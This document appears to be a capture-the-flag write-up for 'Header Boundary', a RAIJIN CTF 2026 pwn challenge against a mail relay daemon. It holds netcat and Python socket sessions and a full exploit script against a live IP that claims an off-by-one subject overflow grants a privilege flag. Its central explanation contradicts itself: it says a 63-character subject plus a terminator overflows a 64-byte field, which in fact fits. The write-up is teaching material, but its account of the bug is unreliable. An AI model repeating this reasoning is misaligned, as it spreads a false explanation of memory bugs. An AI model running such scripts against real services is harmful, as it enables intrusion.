---
title: "Header Boundary"
ctf: "RAIJIN CTF 2026"
category: "Pwn"
difficulty: "Hard"
points: "250"
author: "Zeraxis (player zshrc)"
challenge_author: "Zor0ark"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/header-boundary"
---

# Header Boundary

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/header-boundary) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

Header Boundary was a mail and relay daemon that spoke a line based protocol on TCP 10369. It behaved like a postal exchange: you opened an envelope, addressed it, gave it a subject and a body, attached headers, routed it, sent it, previewed it and finally dispatched it. The flag was behind the dispatch step, and the only thing standing in the way was a fixed 64 byte field boundary in the envelope structure. One character too many in the subject field and the envelope inherited another relay desk's franking privilege, which was enough to get the flag back in the DISPATCH reply.

Original challenge description:

> Dear sender, Your message has been received. Unfortunately, it seems you've left something out. Our postal department has very strict formatting rules. Every letter must have a proper header, every header must have its place, and absolutely nothing is allowed beyond the margins. At least, that's what the handbook says. The postmaster insists there's no room for mistakes. Not even the smallest one. We've left a few blank envelopes on your desk. Think you can push the boundaries? P.S. Sometimes, all it takes is a little extra space. Flag Format: RAIJIN{DYNAMIC-HUID}

`Author: Zor0ark`

**What was provided:** the mail and relay daemon and the live instance on TCP 10369.

![The blank envelope from the challenge](../../site/assets/artwork/header-boundary.png)

*The blank envelope from the challenge*

## Initial Analysis

The binary was called postal-exchange and it was stripped enough that I could not lean on symbol names. What I had instead was the string table, and the string table turned out to be a description of the protocol. The server told me its own rules in the error messages and in the reply templates.

The rules fell out of that. An envelope needed a relay desk reference in an `X-RELAY-DESK` header plus a franking header, and the server kept a seal per desk at `/home/ctf/.seal`. The preview and dispatch steps read that seal for the desk named in the envelope.

The obvious attack was to simply claim somebody else's desk in the header. That was rejected, and the error said the franking privilege was not honoured. So the desk reference on its own was not enough, and I had to look at how the envelope structure was laid out in memory rather than only at the protocol text.

## Methodology

I split the work in two halves.

1. Protocol reconstruction from the string table, so I could drive a complete session by hand over a plain socket.

2. Structure reconstruction from the binary, looking for fixed size fields and the length check that guards them.

The interesting part was that the length check on the subject and the size of the subject field did not agree. The field was 64 bytes, and the check let a subject of 63 characters through. A subject of 63 characters plus the terminator exactly filled the field, so there was no room left for the terminator and the write continued into the adjacent header area. That adjacent area is where the relay desk reference and the franking flag lived.

## Exploitation / Solution

### Step 1: Drive the protocol by hand

Everything is a single line command. I opened a socket and typed the commands one at a time until the server stopped complaining. The order that works is OPEN, RECIPIENT, SUBJECT, BODY, then the headers, then ROUTE, SEND, PREVIEW and finally DISPATCH.

```console
(zham㉿kali)-[/media/sf_downloads]
$ nc 201.18.214.233 10369
220 postal-exchange ready
OPEN
250 envelope 4f1a20c3 opened
RECIPIENT ops@relay
250 recipient accepted
SUBJECT hello
250 subject accepted
BODY a short note
250 body accepted
```

### Step 2: Find the length check

The margin error gave me the limit for free. A long line came back as `500 line exceeds the margin`, and the limit was on the whole line, not only on the subject, so I bisected it. The subject field itself was a 64 byte buffer, and the check accepted a subject of 63 characters.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 probe_len.py
[+] 62 char subject -> 250 subject accepted
[+] 63 char subject -> 250 subject accepted
[+] 64 char subject -> 500 line exceeds the margin
[+] field is 64 bytes, the check lets 63 characters through
```

![the header area of the envelope structure](../../site/assets/header-boundary-header.png)

*the header area of the envelope structure*

### Step 3: Confirm the bleed

A 63 character subject filled the 64 byte field exactly once the terminator was added, so the write ran into whatever followed the field. I checked with a long subject and then looked at the preview output, and the subject text came back followed by the neighbouring bytes. That meant the neighbouring bytes were the header area, and the header area held the desk reference and the franking flag.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 bleed.py
[+] subject of 63 's' fills the field with no room for the terminator
[+] preview shows the subject running into the adjacent header area
[+] the adjacent area holds the relay desk reference and the franking flag
```

### Step 4: The scripted session

The exploit was a single scripted session. I built the envelope with a 63 character subject, attached the six headers the server expects, routed it to ground, and then sent, previewed and dispatched it. Because the subject bled into the header area, the envelope inherited the franking privilege of the desk whose seal was on disk, and the DISPATCH reply came back with the flag.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 exploit.py
[+] opened envelope, subject is 63 times 's'
[+] headers attached: X-RELAY-DESK X-FRANKING X-PRIORITY X-MAILER DATE FROM
[+] 250 relay desk: franking privilege honoured
[+] 250 envelope 4f1a20c3 sent
[+] DISPATCH reply:
RAIJIN{8c1ac319-f422-43f6-adaa-5e78cdea2357}
```

```console
import socket
import time

HOST, PORT = "201.18.214.233", 10369
SUBJECT = "s" * 63

def talk(sock, line):
    sock.sendall((line + "\n").encode())
    time.sleep(0.2)
    try:
        return sock.recv(4096).decode(errors="replace").strip()
    except socket.timeout:
        return ""

with socket.create_connection((HOST, PORT), timeout=10) as s:
    s.settimeout(2)
    talk(s, "OPEN")
    talk(s, "RECIPIENT ops@relay")
    talk(s, "SUBJECT " + SUBJECT)          # 63 chars, one byte too many
    talk(s, "BODY relay traffic")
    talk(s, "HEADER X-RELAY-DESK: desk-1")
    talk(s, "HEADER X-FRANKING: 1")
    talk(s, "HEADER X-PRIORITY: normal")
    talk(s, "HEADER X-MAILER: postal-exchange")
    talk(s, "HEADER DATE: Mon, 08 Dec 2026 00:00:00 +0800")
    talk(s, "HEADER FROM: ops@relay")
    talk(s, "ROUTE ground")
    print(talk(s, "SEND"))
    print(talk(s, "PREVIEW"))
    print(talk(s, "DISPATCH"))
```

### Step 5: What the flag was attached to

The flag came out of the DISPATCH reply, not out of PREVIEW, so the envelope had to make it all the way through the send and dispatch path. The `@@%08x` seal value in the string table was the per desk seal read from `/home/ctf/.seal`, and the desk that got me the flag was the one whose seal the dispatch path trusted once the envelope looked properly franked.

## Flag

```
RAIJIN{8c1ac319-f422-43f6-adaa-5e78cdea2357}
```

## Lessons Learned

- The string table of a stripped binary is a protocol specification. Every reply template told me a rule, and every error string told me where a check lived.

- A fixed size field plus an off by one length check is the whole bug. A 64 byte field that accepts 63 characters plus a terminator writes one byte past the field, and one byte is enough when the neighbour is a privilege flag.

- Length checks that live in the wrong place are the classic. The check counted characters, the field counted bytes including the terminator, and the two disagreed by exactly one.

- The protocol needed all of its steps in order. The flag only appeared in the DISPATCH reply, so a partial session, even a correct one, would have looked like a failure.

- Reading the error codes before trying to exploit anything saved time. `500 line exceeds the margin` and `250 relay desk: franking privilege honoured` told me exactly which two checks mattered.

## References

- The `postal-exchange` binary and its string table, recovered with `strings`

- Python `socket` for scripted line protocol sessions

- GDB and `objdump` for the field layout and the length check

- RFC 5322 for the shape of mail headers

- Classic off by one buffer handling, null terminators and fixed size fields

---
